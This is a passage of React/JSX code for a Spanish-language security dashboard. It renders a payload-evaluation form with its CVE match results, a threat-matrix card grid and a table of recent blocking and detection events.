            <textarea value={simBody} onChange={e => setSimBody(e.target.value)} rows={2} placeholder="Body HTTP opcional" className="w-full bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white font-mono" />
            <button onClick={() => runSimulation()} disabled={loading} className="px-4 py-2 rounded-lg bg-emerald-600 hover:bg-emerald-500 text-white text-sm font-medium flex items-center gap-1.5">
              <Play className="w-4 h-4" /> Evaluar Payload
            </button>

            {simResult && (
              <div className={`p-4 rounded-xl border ${simResult.matched ? 'bg-red-950/40 border-red-600/50' : 'bg-emerald-950/30 border-emerald-600/40'}`}>
                <div className="flex items-center gap-2 font-semibold text-sm">
                  {simResult.matched ? (
                    <><ShieldAlert className="w-5 h-5 text-red-400" /> <span className="text-red-300">EXPLOIT DETECTADO / BLOQUEABLE ({simResult.matches?.length || 0} coincidencia(s))</span></>
                  ) : (
                    <><CheckCircle2 className="w-5 h-5 text-emerald-400" /> <span className="text-emerald-300">Petición limpia (ningún escudo activado)</span></>
                  )}
                </div>
                {simResult.matches && simResult.matches.map((m, i) => (
                  <div key={i} className="mt-2 p-2.5 rounded bg-slate-900/70 text-xs space-y-1">
                    <div className="text-white font-medium">{m.rule_name} <span className="text-emerald-300 font-mono">[{m.cve_id}]</span></div>
                    <div className="text-slate-400">Patrón: {m.pattern_name} ({m.pattern_id}) · Modo: {m.mode}</div>
                    <div className="font-mono text-amber-300 break-all">Fragmento: {m.snippet}</div>
                  </div>
                ))}
              </div>
            )}
          </div>
        </div>
      )}

      {/* Sub-tab 4: Live Events & EU/ES Threat Matrix */}
      {subTab === 'events' && (
        <div className="space-y-6">
          <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-3">
            {EU_THREAT_MATRIX.map(item => (
              <div key={item.name} className="bg-slate-900 border border-slate-700 rounded-xl p-4 space-y-1.5">
                <div className="flex items-center justify-between gap-2">
                  <span className="text-sm font-semibold text-white">{item.name}</span>
                  <AlertTriangle className="w-4 h-4 text-amber-400 shrink-0" />
                </div>
                <div className="text-[11px] text-sky-400 font-mono">{item.source}</div>
                <p className="text-xs text-slate-400">{item.detail}</p>
                <div className="text-xs text-emerald-300 pt-1 border-t border-slate-800">
                  Mitigación Sentinel: {item.mitigation}
                </div>
              </div>
            ))}
          </div>

          <div className="bg-slate-900 border border-slate-700 rounded-xl overflow-hidden">
            <div className="px-4 py-3 border-b border-slate-700 text-sm font-semibold text-white">
              Eventos recientes del Escudo Virtual ({events.length})
            </div>
            {events.length === 0 ? (
              <div className="p-6 text-center text-slate-400 text-sm">
                Sin eventos de bloqueo o detección todavía.
              </div>
            ) : (
              <div className="overflow-x-auto">
                <table className="w-full text-xs">
                  <thead className="bg-slate-800/70 text-slate-300 uppercase">
                    <tr>
                      <th className="p-2.5 text-left">Fecha</th>
                      <th className="p-2.5 text-left">Host</th>
                      <th className="p-2.5 text-left">CVE / Regla</th>
                      <th className="p-2.5 text-left">Acción</th>
                      <th className="p-2.5 text-left">Origen / Ruta</th>
                    </tr>
                  </thead>
                  <tbody className="divide-y divide-slate-800">
                    {events.map(ev => (
                      <tr key={ev.id}>
                        <td className="p-2.5 text-slate-400">{new Date(ev.timestamp * 1000).toLocaleString()}</td>
                        <td className="p-2.5 font-mono text-slate-200">{ev.host_id}</td>
                        <td className="p-2.5 text-white">{ev.cve_id || ev.rule_id}</td>
                        <td className="p-2.5">
                          <span className={`px-2 py-0.5 rounded border uppercase ${
                            ev.action_taken === 'blocked' || ev.action_taken === 'rate_limited'
                              ? 'bg-red-500/20 text-red-300 border-red-500/40'
                              : 'bg-amber-500/20 text-amber-300 border-amber-500/40'
                          }`}>
                            {ev.action_taken}
                          </span>
                        </td>
                        <td className="p-2.5 font-mono text-slate-300">{ev.client_ip} {ev.method} {ev.path}</td>
                      </tr>
                    ))}
                  </tbody>
                </table>
              </div>
            )}
          </div>
        </div>
      )}
    </div>
  );
}
